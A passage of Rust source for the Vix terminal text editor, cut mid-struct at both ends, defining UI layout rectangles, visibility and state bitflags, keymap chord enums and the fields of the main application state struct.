    pub hyperlink_regions: Vec<(Rect, Vec<String>)>,
    /// Editor viewport rectangle.
    pub editor: Rect,
    /// Code-overview minimap rectangle (a column at the right of the editor),
    /// when enabled. Zero-sized when off.
    pub minimap: Rect,
    /// Editor vertical-scrollbar rectangle (the column right of the editor text).
    pub scrollbar: Rect,
    /// Editor horizontal-scrollbar rectangle (the row below the editor text),
    /// shown when not soft-wrapping and a line overflows.
    pub editor_hscrollbar: Rect,
    /// The whole editor region (inner of the editor block), used to lay out and
    /// hit-test the split panes and their dividers.
    pub editor_region: Rect,
    /// Explorer pane rectangle.
    pub explorer: Rect,
    /// Explorer horizontal-scrollbar rectangle (bottom row), on overflow.
    pub explorer_hscrollbar: Rect,
    /// Message-drawer rectangle.
    pub messages: Rect,
    /// Message-drawer horizontal-scrollbar rectangle (bottom row), on overflow.
    pub messages_hscrollbar: Rect,
    /// Bottom-dock rectangle (valid while the bottom dock is shown).
    pub bottom_dock: Rect,
    /// Bottom-dock horizontal-scrollbar rectangle (bottom row), on overflow.
    pub bottom_hscrollbar: Rect,
    /// Row list rectangle of the open chooser overlay (recent files), so a
    /// click can hit-test which row was picked.
    pub chooser: Rect,
    /// Row-list rectangle of the open file browser (File → Open…), so a click
    /// can hit-test which row was picked and paging knows the view height.
    pub file_browser: Rect,
    /// Column-header rectangles (action, keys) of the keyboard-shortcut
    /// overlay, so a click can sort by that column.
    pub help_headers: [Rect; 2],
    /// Body (data-rows) rectangle of the keyboard-shortcut overlay, used to
    /// size paging and clamp the scroll.
    pub help_body: Rect,
    /// Column-header rectangles (action, keys) of the keybinding editor
    /// overlay (Vix → Keybindings…), so a click can sort by that column.
    pub keybinding_editor_headers: [Rect; 2],
    /// Body (data-rows) rectangle of the keybinding editor overlay, used to
    /// size paging, clamp the scroll, and hit-test a row click.
    pub keybinding_editor_body: Rect,
    /// Glyph-grid rectangle of the open Nerd Font palette, so a click can
    /// hit-test which cell was picked.
    pub nerd_palette: Rect,
    /// Row-list rectangle of the open ASCII panel, so a click can hit-test which
    /// row was picked.
    pub ascii_panel: Rect,
    /// Body (data-rows) rectangle of the open table editor, used to size paging
    /// and the scroll window.
    pub edit_table: Rect,
    /// Body (data-rows) rectangle of the open Column View overlay, used to
    /// size paging and the scroll window.
    pub column_view: Rect,
    /// Body rectangle of the open outline editor, used to size paging and the
    /// scroll window.
    pub edit_outline: Rect,
    /// Body rectangle of the open structured-value (JSON/YAML) editor.
    pub edit_value: Rect,
    /// Body rectangle of the open byte (hex) editor.
    pub edit_bytes: Rect,
    /// Text rows of the open Large File Viewer (T733).
    pub large_file: Rect,
    /// Body rectangle of the open SQL statement editor.
    pub edit_sql: Rect,
    /// Screen rectangle of the shown integrated terminal (T631): mouse
    /// selection, wheel scrolling and forwarded mouse reports map into it.
    pub terminal: Rect,
    /// Schema-tree body of the open DB workbench, for paging/scroll sizing.
    pub db_tree: Rect,
    /// Query-editor body of the open DB workbench.
    pub db_editor: Rect,
    /// Results-grid body (data rows) of the open DB workbench.
    pub db_results: Rect,
    /// Row-list rectangle of the open X11 color palette, so a click can hit-test
    /// which row was picked.
    pub x11_panel: Rect,
    /// Row-list rectangle of the open theme editor, for click-to-select.
    pub theme_editor: Rect,
    /// The undo tree panel's row area (T638), for mouse hit-testing.
    pub undo_tree: Rect,
    /// Row-list rectangle of the media-type picker, for click-to-select.
    pub media_type_panel: Rect,
    /// Row-list rectangle of the Todo Tree, for click-to-select.
    pub todo_tree: Rect,
    /// Row-list rectangle of the HL7 message view, for click-to-select.
    pub hl7_panel: Rect,
    /// Row-list rectangle of the FHIR Bundle viewer, for click-to-select.
    pub fhir_bundle: Rect,
    /// Row-list rectangle of the pick-one list overlay (Local History, run
    /// configurations, definition peek), for click-to-select.
    pub choice_list: Rect,
    /// Row-list rectangle of the open HTML character palette, so a click can
    /// hit-test which row was picked.
    pub html_panel: Rect,
    /// Row-list rectangle of the open System Information panel, so a click can
    /// hit-test which row was picked.
    pub system_info: Rect,
    /// List rectangle of the open LSP Status panel (T732), for click
    /// hit-testing.
    pub lsp_status: Rect,
    /// Text rectangle of the open welcome panel, for mouse-wheel scrolling.
    pub welcome: Rect,
    /// Row-list rectangle of the open File Information panel, for click hit-testing.
    pub file_info: Rect,
    /// Text Information panel row list rect (for click-to-select).
    pub text_info: Rect,
    /// Snippets picker row list rect (for click-to-select).
    pub snippets: Rect,
    /// Transcript rectangle of the open AI chat panel, for mouse-wheel scrolling.
    pub ai_panel: Rect,
    /// Row-list rectangle of the test-results panel, for click-to-jump.
    pub test_panel: Rect,
    /// Row-list rectangle of the Debug panel (T617), for paging and clicks.
    pub debug_panel: Rect,
    /// Row-list rectangle of the open contact browser, for click hit-testing.
    pub contacts: Rect,
    /// Row-list rectangle of the open vCard view, for click hit-testing.
    pub vcard: Rect,
    /// Suggestion-list rectangle of the open spell-suggestion popup, so a click
    /// can hit-test which suggestion was picked.
    pub spell_suggest: Rect,
    /// Rectangle of the open right-click context menu, for click hit-testing.
    pub context_menu: Rect,
    /// File-list rectangle of the open git changes panel, so a click can hit-test
    /// which row was picked.
    pub git_panel: Rect,
    /// Status-bar git/branch segment rectangle, so a click opens the Git panel.
    pub git_status_bar: Rect,
    /// Row-list rectangle of the open T207 commit-list panel, so a click can
    /// hit-test a row.
    pub git_log: Rect,
    /// Row-list rectangle of the open Git graph (T681), so a click can
    /// hit-test a row.
    pub git_graph: Rect,
    /// Row-list rectangle of the open OC panel (T702), so a click can hit-test
    /// a row.
    pub oc: Rect,
    /// The IM dock panel (T752), so a click can focus it.
    pub im: Rect,
    /// The IM panel's conversation list, so a click can select a row.
    pub im_list: Rect,
    /// Row-list rectangle of the open outline panel, so a click can hit-test a row.
    pub outline: Rect,
    /// Row-list rectangle of the open Conflict overlay (T556), so a click can
    /// hit-test a row.
    pub conflict_list: Rect,
    /// Row-list rectangle of the outline sidebar dock, for click-to-jump.
    pub outline_dock: Rect,
    /// Inner content rectangle of the open find / replace box, so a click can
    /// focus the Find or Replace field.
    pub search: Rect,
    /// Clickable button rectangles in the find box: the Case/Word/Regex toggles,
    /// the Replace-mode and scope options, and, in replace mode, the Once/Ask/All
    /// replace buttons. `Rect::default()` when not shown.
    pub search_case: Rect,
    /// See [`Self::search_case`].
    pub search_smartcase: Rect,
    /// See [`Self::search_case`].
    pub search_word: Rect,
    /// See [`Self::search_case`].
    pub search_regex: Rect,
    /// The Replace option: turns the find box into a find-and-replace in place.
    /// See [`Self::search_case`].
    pub search_replace_toggle: Rect,
    /// The scope option: cycles this buffer → files → workspace, carrying the
    /// query with it. See [`Self::search_case`].
    pub search_scope: Rect,
    /// See [`Self::search_case`].
    pub search_once: Rect,
    /// See [`Self::search_case`].
    pub search_ask: Rect,
    /// See [`Self::search_case`].
    pub search_all: Rect,
    /// Inner content rectangle of the open calendar box, so a click can insert a
    /// date-time line or a calendar day.
    pub calendar: Rect,
    /// Inner content rectangle of the open clock box, so a click can hit-test
    /// which time row was picked.
    pub clock: Rect,
}

/// LSP hover tooltip overlay: the text the server returned for the symbol under
/// the cursor.
pub struct HoverPopup {
    /// Hover text (plain text / lightly-rendered markdown).
    pub text: String,
}

pub use completion::CompletionPopup;

bitflags::bitflags! {
    /// Which of [`App`]'s UI surfaces are currently shown (T149): each bit is
    /// an independent, freely-combinable toggle — the explorer and the message
    /// drawer can both be open, the calendar and the clock can both be open —
    /// not one of several mutually-exclusive modes, so a bitset (not an enum)
    /// is the right shape, and grouping them into a plain sub-struct would only
    /// relocate `clippy::struct_excessive_bools`. Several mirror a persisted
    /// `Settings` default at startup ([`Visible::initial`]); the rest start
    /// hidden, except inlay hints.
    #[derive(Clone, Copy, Debug, PartialEq, Eq)]
    pub struct Visible: u16 {
        /// The explorer (left dock) pane.
        const EXPLORER = 1 << 0;
        /// The message drawer (right dock).
        const MESSAGES = 1 << 1;
        /// The bottom status bar.
        const STATUS_BAR = 1 << 2;
        /// The editor's right-side scroll bar.
        const SCROLLBAR = 1 << 3;
        /// The bottom dock (log/output/data panel).
        const BOTTOM_DOCK = 1 << 4;
        /// The breadcrumb bar (file ▸ symbol) above the editor.
        const BREADCRUMBS = 1 << 5;
        /// The Debug panel (stack / variables / watch).
        const DEBUG_PANEL = 1 << 6;
        /// The test-results panel.
        const TEST_PANEL = 1 << 7;
        /// The calendar box.
        const CALENDAR = 1 << 8;
        /// The clock box.
        const CLOCK = 1 << 9;
        /// A vertical guide at the [`crate::ui::RULER_COLUMN`] text column.
        /// Session-only; toggled with `toggle_ruler`.
        const RULER = 1 << 10;
        /// LSP inlay hints (toggled via `view.inlay_hints`).
        const INLAY_HINTS = 1 << 11;
        /// The Pomodoro dialog. The timer keeps running in the background while
        /// this is clear; the break alert re-opens it.
        const POMODORO = 1 << 12;
        /// The coverage gutter. While it is shown, the git diff gutter is skipped
        /// for the active tab -- both use the same gutter-sign column, so only
        /// one shows at a time.
        const COVERAGE = 1 << 13;
        /// The bottom dock shows live backlinks for the active node.
        const BACKLINKS_FOLLOW = 1 << 14;
        /// The docked agent plan pane (T635, `ai.agent_plan_dock`).
        const AGENT_PLAN = 1 << 15;
    }
}

impl Visible {
    /// The startup set: the surfaces whose visibility is a persisted preference
    /// take it from `settings`; inlay hints start on; everything else starts
    /// hidden.
    fn initial(settings: &Settings) -> Self {
        let mut v = Visible::INLAY_HINTS;
        v.set(Visible::EXPLORER, settings.panels.show_explorer);
        v.set(Visible::MESSAGES, settings.panels.show_messages);
        v.set(Visible::BOTTOM_DOCK, settings.panels.show_bottom_dock);
        v.set(
            Visible::STATUS_BAR,
            settings.secondary_panels.show_status_bar,
        );
        v.set(
            Visible::BREADCRUMBS,
            settings.secondary_panels.show_breadcrumbs,
        );
        v.set(Visible::SCROLLBAR, settings.viewport.show_scrollbar);
        v
    }
}

/// Which Emacs-keymap chord prefix is pending (T149): at most one at a time —
/// the next key completes it — so an enum rather than six bools. A state
/// with two prefixes both "pending" was never meaningful and is now
/// unrepresentable; `reset_keymap_modes` clears whichever one is pending
/// (before T149 it cleared only `C-x`, so a pending `C-c …` chord survived a
/// keymap switch). Always `None` in the non-Emacs keymaps.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum EmacsChord {
    /// No chord pending.
    None,
    /// `Ctrl+X` pressed; the next key completes the chord.
    CtrlX,
    /// `Ctrl+C` pressed (the Org command family, e.g. `C-c C-t`, `C-c C-c`).
    CtrlC,
    /// `C-c C-x` pressed (the extended Org family); waiting for the third key.
    CtrlCCtrlX,
    /// `C-c p` pressed (the `project.*` family); waiting for the third key.
    CtrlCP,
    /// `C-c p c` pressed; waiting for the fourth key.
    CtrlCPC,
    /// `C-c p c m` pressed (the `project.subproject.*` family); waiting for
    /// the fifth key.
    CtrlCPCM,
}

/// Whether a keyboard macro is being recorded or replayed right now (T149)
/// — see `App::macro_state`.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Default)]
pub enum MacroState {
    /// Neither recording nor replaying.
    #[default]
    Idle,
    /// Capturing editor keys into `App::macro_keys`.
    Recording,
    /// Replaying `App::macro_keys` at the cursor.
    Playing,
}

/// Which modal-engine (T113/T114) pending sub-state, if any, the very next
/// key resolves (T149) — see `App::modal_pending`. Structurally exclusive:
/// `modal_key` consumes a pending register-select before it could ever check
/// for a pending `gg`, and setting either happens only once the other is
/// already resolved.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Default)]
pub enum ModalPending {
    /// Neither is pending.
    #[default]
    None,
    /// Waiting for the second `g` of `gg`.
    G,
    /// Waiting for the register-name letter after `"` (e.g. `"a`).
    RegisterSelect,
    /// Waiting for the textobject letter after `]` (`]f`, `]c`, `]a`, T616).
    BracketNext,
    /// Waiting for the textobject letter after `[` (`[f`, `[c`, `[a`, T616).
    BracketPrev,
}

bitflags::bitflags! {
    /// The last 14 single-purpose `App` toggles (T149, final slice) with no
    /// shared mutual-exclusion or grouping story with each other — unlike
    /// [`Visible`] (all genuinely independent UI-surface toggles) or
    /// [`EmacsChord`]/[`MacroState`]/[`ModalPending`] (mutually exclusive
    /// modes), these are just miscellaneous facts that happen to each be a
    /// bool: a theme-pick overlay, a pending git status, a dirty scrollbar,
    /// and so on are all unrelated and can all be true at once, which is
    /// exactly what makes a bitset (not an enum) the right shape, same
    /// reasoning as `Visible`. See each constant's own doc for what it
    /// means and who reads/writes it.
    #[derive(Clone, Copy, Debug, PartialEq, Eq)]
    pub struct AppFlags: u16 {
        /// Whether [`App::x11_panel`] was opened *from* the theme editor to
        /// pick a slot's color, rather than from Tools → X11 Colors to
        /// insert a hex value into a buffer — its `Enter` handler branches
        /// on this.
        const THEME_EDITOR_PICKING = 1 << 0;
        /// While set, command output lines are also captured for test
        /// parsing.
        const TEST_CAPTURE = 1 << 1;
        /// Whether [`App::clip`] holds a cut (move) rather than a copy.
        const CLIP_CUT = 1 << 2;
        /// Overwrite (type-over) mode: typed characters replace the one
        /// under the cursor instead of inserting. Session-only; toggled
        /// with `toggle_overwrite_mode`.
        const OVERWRITE = 1 << 3;
        /// Set by the `suspend` action; the main loop suspends the process
        /// (`SIGTSTP`) on Unix and clears it on resume.
        const SUSPEND_REQUESTED = 1 << 4;
        /// Whether the workspace root is a git work tree (checked once at
        /// startup).
        const GIT_REPO = 1 << 5;
        /// Whether spell-checking (red underline in comments/strings) is
        /// enabled.
        const SPELLCHECK = 1 << 6;
        /// When set, the calendar opens/creates the selected day's
        /// Org-roam daily note on Enter instead of inserting the date
        /// string.
        const CALENDAR_DAILIES = 1 << 7;
        /// Set to request application exit.
        const SHOULD_QUIT = 1 << 8;
        /// Whether `project_command_cache`/`project_history`/
        /// `project_last_command` have been loaded from the session store
        /// yet this run. Guards both the lazy load (so it happens at most
        /// once) and the save on exit (so a run that never touches a
        /// `project.*` action does not overwrite previously saved project
        /// state with empty defaults).
        const PROJECT_SESSION_LOADED = 1 << 9;
        /// Set while the editor scrollbar thumb is being dragged, so the
        /// drag keeps scrolling even if the pointer drifts off the
        /// one-column track.
        const SCROLLBAR_ACTIVE = 1 << 10;
        /// Set while the split divider is being dragged to resize the
        /// panes.
        const SPLIT_RESIZE = 1 << 11;
        /// Emacs keymap: a `Ctrl+U` universal argument is pending, applying
        /// to the next command (used by `C-u C-c C-t` to close a task
        /// *with* a note).
        const EMACS_UNIVERSAL = 1 << 12;
        /// Vi / Spacemacs keymaps: set in Insert mode, clear in Normal
        /// mode. Meaningless in the non-modal keymaps.
        const MODAL_INSERT = 1 << 13;
        /// A left-drag that started in the editor is in progress (T581): the
        /// drag keeps extending the selection and autoscrolling even when
        /// the pointer leaves the editor rectangle.
        const EDITOR_DRAG = 1 << 14;
        /// The running test command was cancelled: its suite's outcome is
        /// "cancelled" whatever it printed (T818).
        const TEST_CANCELLED = 1 << 15;
    }
}

/// The whole application state.
#[non_exhaustive]
pub struct App {
    /// Workspace root directory.
    pub root: PathBuf,
    /// All folders in the current workspace (the first is `root`). The fuzzy file
    /// finder and project search span every folder; folders are added via
    /// File → Add Folder to Workspace and persisted in a `.vix-workspace` file.
    pub(crate) workspace_folders: Vec<PathBuf>,
    /// Tabbed text editor.
    pub editor: Editor,
    /// File explorer pane.
    pub(crate) explorer: Explorer,
    /// Message drawer.
    pub messages: Messages,
    /// The always-on stall record's App side (T921): the action the current
    /// input ran, the log's path, and whether this session announced it.
    pub stall: crate::stall::StallState,
    /// Menu-bar state.
    pub menu: Menu,
    /// Command palette, when open.
    pub palette: Option<Palette>,
    /// Find / replace toolbar, when open.
    pub(crate) search: Option<SearchBar>,
    /// Interactive query-replace session, when active.
    pub(crate) query_replace: Option<QueryReplace>,
    /// The `:s///c` (T841) state beside `query_replace`, when that session
    /// is an Ex substitute rather than the Find box's query-replace.
    pub(crate) ex_confirm: Option<ex_substitute::ExConfirm>,
    /// Interactive structural (T201) query-replace session, when active.
    pub(crate) structural_replace: Option<StructuralReplace>,
    /// The in-progress structural-replace prompt sequence: whether it's
    /// for the workspace-wide flow rather than buffer/selection, and (once
    /// the pattern prompt is answered) the compiled pattern plus its
    /// original text, awaiting the replacement-template prompt.
    pending_structural: (bool, Option<(vix_structural_replace::Pattern, String)>),
    /// Offline structural expansions and textobject selections, newest
    /// last, so Shrink Selection can undo them without a language server
    /// (T616).
    node_expansions: Vec<textobjects::NodeExpansion>,
    /// Workspace-wide search panel, when open.
    pub(crate) workspace_search: Option<WorkspaceSearch>,
    /// The call or type hierarchy asked for or shown (T620), kept while its
    /// result list is open so `Alt+D` can flip the direction.
    hierarchy: Option<hierarchy::HierarchyView>,
    /// Active jump-to-line labels: `(label, 0-based line)` for each visible line,
    /// with the label prefix typed so far. `None` when jump mode is off.
    pub(crate) jump: Option<JumpMode>,
    /// Single-line prompt, when open.
    pub prompt: Option<Prompt>,
    /// In-progress paste operation, when active.
    pub(crate) paste: Option<PasteOp>,
    /// Pending confirmation, when active.
    pub(crate) confirm: Option<Confirm>,
    /// The Save As target an open [`App::confirm`] asks to overwrite (T654).
    /// Kept outside [`ConfirmKind`] so that published enum keeps its 1.x
    /// variants; it only counts while the confirm still names this path.
    save_as_overwrite: Option<PathBuf>,
    /// The source of the project environment now applied to spawned
    /// processes (T667), shown in the status bar.
    pub(crate) project_env_source: Option<vix_project_env::Source>,
    /// The active environment's display label (a user detector's own name).
    pub(crate) project_env_label: Option<String>,
    /// Names of the extra variables the active detector's command ran with
    /// (comma-separated; empty for built-in sources).
    pub(crate) project_env_extra: String,
    /// Pending "trust this workspace's scripts?" prompt (T132), when active.
    pub(crate) script_trust: Option<ScriptTrustPrompt>,
    /// When [`App::script_trust`] last opened. Keys arriving sooner than
    /// [`SCRIPT_TRUST_KEY_GUARD`] after this are ignored (T655), so a key
    /// typed ahead of a startup/reload prompt can't answer it. Public so tests
    /// can backdate it instead of sleeping. (Kept here rather than on
    /// [`ScriptTrustPrompt`], whose public fields make adding one a breaking
    /// change.)
    pub(crate) script_trust_opened_at: Option<std::time::Instant>,
    /// Finds a program on `PATH`, for the built-in language servers. `None`
    /// (an `App` that was never [`App::start`]ed, such as a test's) turns
    /// the built-ins off; `start` sets the real lookup, and tests can set a
    /// stand-in.
    pub(crate) lsp_probe: Option<fn(&str) -> bool>,
    /// The built-in language servers' state as of the last
    /// [`App::add_builtin_lsp_servers`]: `None` when this workspace gets
    /// none (only a trusted local workspace with language servers on does),
    /// else the languages (`language_id`s) already looked up on `PATH`,
    /// found or not, so each is looked up once, when its first file opens
    /// (T830).
    pub(crate) builtin_lsp: Option<std::collections::HashSet<&'static str>>,
    /// The project settings layer in effect (T627), when this workspace's
    /// `.vix/settings.toml` was merged into [`App::settings`]; `None` when
    /// [`App::settings`] is the user settings alone.
    project_settings: Option<Box<project_settings::ProjectLayer>>,
    /// Project-wide replace preview awaiting confirmation, when open.
    pub(crate) replace_confirm: Option<ReplaceConfirm>,
    /// The version of each `replace_confirm` target the user previewed,
    /// and the plan's origin and scope (T864), while it is open.
    pub(crate) replace_review: Option<ReplaceReview>,
    /// Baseline for the T211 editable search-results buffer (**Alt+E** from
    /// workspace search, or `search.edit_results`), if one is open: one row
    /// per line the buffer started with, diffed against the buffer's current
    /// lines on save. `None` when no such buffer is open.
    wgrep_baseline: Option<Vec<WgrepBaseline>>,
    /// The apply-diff-back-to-sources preview for the editable search-results
    /// buffer, awaiting confirmation (reuses `ReplaceConfirm`'s shape --
    /// per-file new contents, a summary line per file, a scroll offset --
    /// but is a distinct field from `replace_confirm` since the two confirms
    /// have different wording and are never open at the same time).
    pub(crate) wgrep_confirm: Option<ReplaceConfirm>,
    /// The previewed version of each `wgrep_confirm` target (T864).
    wgrep_review: Option<ReplaceReview>,
    /// `(path, 1-based line, new text)` for each line the pending
    /// `wgrep_confirm` will write, so applying it can re-baseline those
    /// exact lines afterward without re-reading anything back off disk.
    wgrep_pending_edits: Vec<(PathBuf, usize, String)>,
    /// The open T636 directory listing (`explorer.edit_directory`): which
    /// directory and the entries its buffer was rendered from. `None` when
    /// no listing is open.
    dir_edit: Option<dir_edit::DirEditSession>,
    /// A diffed directory listing awaiting confirmation, when open.
    pub(crate) dir_edit_confirm: Option<dir_edit::DirEditConfirm>,
    /// Pending unsaved-changes prompt (close tab / quit), when active.
    pub(crate) unsaved: Option<UnsavedPrompt>,
    /// What [`App::unsaved`] leads to when it is not closing or quitting.
    after_unsaved: Option<AfterUnsaved>,
    /// Tabs answered "don't save" in the open walk. They stay dirty until
    /// the walk finishes, so cancelling it loses nothing.
    unsaved_discarded: Vec<usize>,
    /// Spell-suggestion popup (Ctrl+;), when open.
    pub(crate) spell_suggest: Option<SpellSuggest>,
    /// Editor right-click context menu, when open.
    pub(crate) context_menu: Option<ContextMenu>,
    /// Git changes panel (stage/unstage/commit), when open.
    pub(crate) git_panel: Option<GitPanel>,
    /// Which rows the Git changes panel lists (T800d): the whole repository
    /// by default (as fugitive's `:Git`), or only the workspace folder or the
    /// active file's subproject; `f` in the panel cycles it.
    pub(crate) git_panel_scope: crate::git::PathScope,
    /// The directory the open **Git → Grep** prompt searches (T800d): set by
    /// `git.grep_subproject`, `None` for the whole tree under the root.
    #[cfg(feature = "git")]
    pub(crate) git_grep_scope: Option<crate::git::PathScope>,
    /// The open list chooser (branch, stash, recent files, ...), if any. One slot
    /// for all of them: two choosers cannot be open at once (T611 step 2).
    pub(crate) chooser: Option<chooser::Chooser>,
    /// The open read-only info or picker panel (Nerd palette, ASCII, media type,
    /// system info, LSP status, file info, text info), if any. One slot for all of
    /// them: two cannot be open at once (T611 step 2).
    pub(crate) info: Option<info_panel::InfoPanel>,
    /// The open full-screen edit surface (table, outline, JSON/YAML, byte, SQL
    /// editor or Org Column View), if any. One slot for all of them: two cannot
    /// be open at once (T611 step 2).
    pub(crate) edit: Option<edit_surface::EditSurface>,
    /// Interactive commit-list panel (T207: **Git → Log → Browse Log…** /
    /// **File History**), when open.
    pub(crate) git_log: Option<crate::git::LogPanel>,
    /// The interactive Git graph overlay (T681), when open.
    pub(crate) git_graph: Option<crate::git_graph::Panel>,
    /// The interactive rebase todo overlay (T633: **Git → Rebase →
    /// Interactive Rebase…**), when open.
    pub(crate) git_rebase: Option<crate::git::RebaseTodo>,
    /// The three-pane merge editor (T937: **Git → Merge Editor…**), when
    /// open.
    pub(crate) git_merge: Option<crate::conflict_tool::merge::MergeEditor>,
    /// The OC container panel (T702-T704), when open.
    pub(crate) oc: Option<crate::oci_panel::Panel>,
    /// The IM menu's state: inbox, dock panel, connections (T752).
    pub(crate) im: im::ImState,
    /// An IM dialog (account picker, share or clear confirm), when open.
    pub(crate) im_dialog: Option<im::ImDialog>,
    /// The problem matcher the next `run_command_in` uses (a `tasks.toml`
    /// task's `matcher`), else `auto` (T632).
    pending_matcher: Option<crate::tasks::matcher::MatcherSpec>,
    /// The problem scan of the command now running (T632).
    task_scan: Option<task_problems::TaskScan>,
    /// The last scanned run's problems, walked by Go → Next/Previous Error
    /// (T632).
    pub(crate) task_problems: crate::tasks::matcher::ProblemList,
    /// The Rhai scripting engine (`crates/vix-script`), built once at
    /// startup. Loading/reloading scripts rebuilds `scripts`, not this.
    #[cfg(feature = "script")]
    script_runtime: vix_script::Runtime,
    /// Every currently-loaded script (`App::load_scripts`/`reload_scripts`),
    /// in discovery order (global scripts, then project scripts, sorted by
    /// file stem within each — see `vix_script::discover`).
    #[cfg(feature = "script")]
    scripts: Vec<vix_script::LoadedScript>,
    /// Accepted key binding overrides — persisted (`keybindings.toml`,
    /// T104i) and every loaded script's `bind_key` requests (T104j) —
    /// keyed on the `vix-macros` token, value the
    /// `App::run_action`-dispatchable id. Built by
    /// `App::resolve_key_overrides`, consulted by `App::override_key`,
    /// the `on_key` choke point every keymap's own dispatch runs after.
    key_overrides: std::collections::HashMap<String, String>,
    /// Where plugins and `plugins.lock` live. `None` — the normal case —
    /// uses the user's config directory; set via [`App::with_plugin_paths`]
    /// to keep a run out of it (tests, embedders). When set, its
    /// `scripts_dir` is also the global scripts directory.
    #[cfg(feature = "script")]
    pub(crate) plugin_paths: Option<vix_script::plugins::PluginPaths>,
    /// A script's `prompt(...)` request awaiting an answer, while
    /// `App::prompt` (`PromptKind::Script`) is open.
    #[cfg(feature = "script")]
    pending_script_prompt: Option<PendingScriptPrompt>,
    /// Recent clipboard entries (copies/cuts), most-recent first, for the
    /// paste-from-history picker.
    pub(crate) clipboard_ring: Vec<String>,
    /// Read-only diff overlay (Tools → Compare With File…), when open.
    pub(crate) diff_view: Option<DiffViewState>,
    /// File browser overlay (File → Open…), when open.
    pub(crate) file_browser: Option<crate::file_browser_panel::Panel>,
    /// State for an in-progress Org-capture wizard, while its prompts are
    /// being answered.
    pending_capture: Option<PendingCapture>,
    /// The template awaiting the final review-buffer step of a capture, while
    /// that prompt is open.
    capture_review: Option<vix_org_capture::CaptureTemplate>,
    /// The file the byte editor edits directly (a binary file opened from the
    /// confirmation, T571), or `None` when it edits the active text buffer.
    edit_bytes_file: Option<PathBuf>,
    /// The Large File Viewer overlay (T733), when open.
    pub(crate) large_file: Option<crate::large_file::Viewer>,
    /// PDF preview (T803): Poppler, the limits and the worker channel.
    pub(crate) pdf: pdf::State,
    /// DB workbench overlay (`spec/db`), when open.
    pub db: Option<crate::db::Browser>,
    /// X11 color palette overlay, when open.
    pub(crate) x11_panel: Option<X11Panel>,
    /// Theme editor overlay (T202), when open.
    pub(crate) theme_editor: Option<vix_theme_editor_panel::Panel>,
    /// The theme editor's committed baseline, to revert to if the editor is
    /// closed (`Esc`) without saving. `None` when the editor is closed.
    theme_editor_baseline: Option<String>,
    /// Undo tree overlay (T638) and what `Esc` restores, when open.
    pub(crate) undo_tree: Option<undo_tree::UndoTreeState>,
    /// Todo Tree overlay (comment tags grouped by tag or file), when open.
    pub(crate) todo_tree: Option<crate::todo_tree::Panel>,
    /// HL7 message view overlay, when open.
    pub(crate) hl7_panel: Option<crate::hl7::Panel>,
    /// An in-flight HL7 send: the target shown to the user and the receiver
    /// for the background thread's outcome. Never persisted.
    #[cfg(feature = "http")]
    hl7_rx: Option<hl7::Hl7Pending>,
    /// The last `host:port` typed for an HL7 send, kept in memory only so the
    /// prompt can be pre-filled; never written to disk.
    #[cfg(feature = "http")]
    hl7_endpoint: String,
    /// Timeouts and reply cap for HL7 sends (the library defaults; tests
    /// shorten the reply timeout to exercise a silent peer).
    #[cfg(feature = "http")]
    pub(crate) hl7_send_options: crate::hl7::net::SendOptions,
    /// FHIR Bundle viewer overlay (T684), when open.
    pub fhir_bundle: Option<crate::fhir::BundlePanel>,
    /// The pick-one list overlay (Local History, run configurations, definition
    /// peek), when open.
    pub(crate) choice_list: Option<ide_parity::ChoiceList>,
    /// Why the last code-action request was made (routes the reply).
    pub(crate) code_action_intent: ide_parity::CodeActionIntent,
    /// The cleanup before commit (T938) waiting on a language server, with
    /// the commit it runs before.
    #[cfg(feature = "git")]
    pub(crate) commit_cleanup: Option<commit_cleanup::CommitCleanup>,
    /// A Peek Definition request is in flight: show the reply as a peek.
    pub(crate) peek_pending: bool,
    /// The open palette is Search Everywhere (an unprefixed query searches
    /// files, commands and symbols together).
    pub(crate) palette_everywhere: bool,
    /// The file whose language server answered the open workspace-symbol
    /// results panel (T924): while that server is not ready the panel says
    /// so. Set by `show_workspace_symbols`, cleared by any other LSP list.
    pub(crate) lsp_symbols_from: Option<PathBuf>,
    /// Where Local History keeps snapshots; `None` uses the user's config
    /// directory (tests point it at a temporary directory).
    pub local_history_root: Option<PathBuf>,
    /// Hot-exit backups and the recovery offers still to show (T629).
    pub(crate) hot_exit: hot_exit::HotExitState,
    /// The last FHIR response body, held in memory only (never written to
    /// disk) so the Bundle viewer can open on it.
    fhir_last: Option<String>,
    /// The rows of the last Bundle reply, read once when it arrived and keyed
    /// to the tab it opened in, so opening the viewer on that tab does not
    /// read the Bundle again (T814). Used once, then dropped.
    fhir_rows: Option<fhir::FhirRows>,
    /// The lifetime of what `fhir_last` and the open Bundle viewer came
    /// from (T805): a reply is memory-only, and so is every entry opened
    /// from it; a Bundle read from an ordinary buffer keeps that buffer's.
    fhir_retention: crate::editor::Retention,
    /// Receiver of an in-flight FHIR exchange (background thread).
    #[cfg(feature = "http")]
    fhir_rx: Option<std::sync::mpsc::Receiver<Result<fhir_http::Reply, crate::fhir::FhirError>>>,
    /// The FHIR exchange in flight, a write awaiting its yes, and the
    /// versions seen per resource (T807), in memory only.
    #[cfg(feature = "http")]
    fhir_net: fhir_http::FhirNet,
    /// Receiver for an in-flight HTTP request's response (background `curl`).
    #[cfg(feature = "http")]
    http_rx: Option<std::sync::mpsc::Receiver<Result<crate::http_client::Response, String>>>,
    /// The `# @name` of the in-flight HTTP request, if it has one.
    #[cfg(feature = "http")]
    http_pending_name: Option<String>,
    /// Responses of `# @name`d requests already sent, for `{{name.response…}}`.
    #[cfg(feature = "http")]
    http_named: std::collections::HashMap<String, crate::http_client::Response>,
    /// File and origin pairs whose secret variables the user agreed to send
    /// this session, in a trusted workspace (T848).
    #[cfg(feature = "http")]
    http_consented: std::collections::HashSet<HttpConsentKey>,
    /// The consent the open secret-variable confirmation would grant (T848).
    #[cfg(feature = "http")]
    http_consent_pending: Option<HttpConsentKey>,
    /// A consent just given, good for the one send it was asked for (T848).
    #[cfg(feature = "http")]
    http_consent_once: Option<HttpConsentKey>,
    /// Real-time collaboration state (T695); a zero-size stand-in unless the
    /// `cowork` feature is on.
    pub(crate) cowork: cowork_state::State,
    /// Jupyter kernels (T734c); a zero-size stand-in unless the `jupyter`
    /// feature is on.
    pub(crate) jupyter: jupyter_state::State,
    /// HTML character palette overlay, when open.
    pub(crate) html_panel: Option<HtmlPanel>,
    /// Workspace Dashboard overlay, when open.
    pub(crate) dashboard: Option<Dashboard>,
    /// QR code overlay (rendered Unicode art), when open.
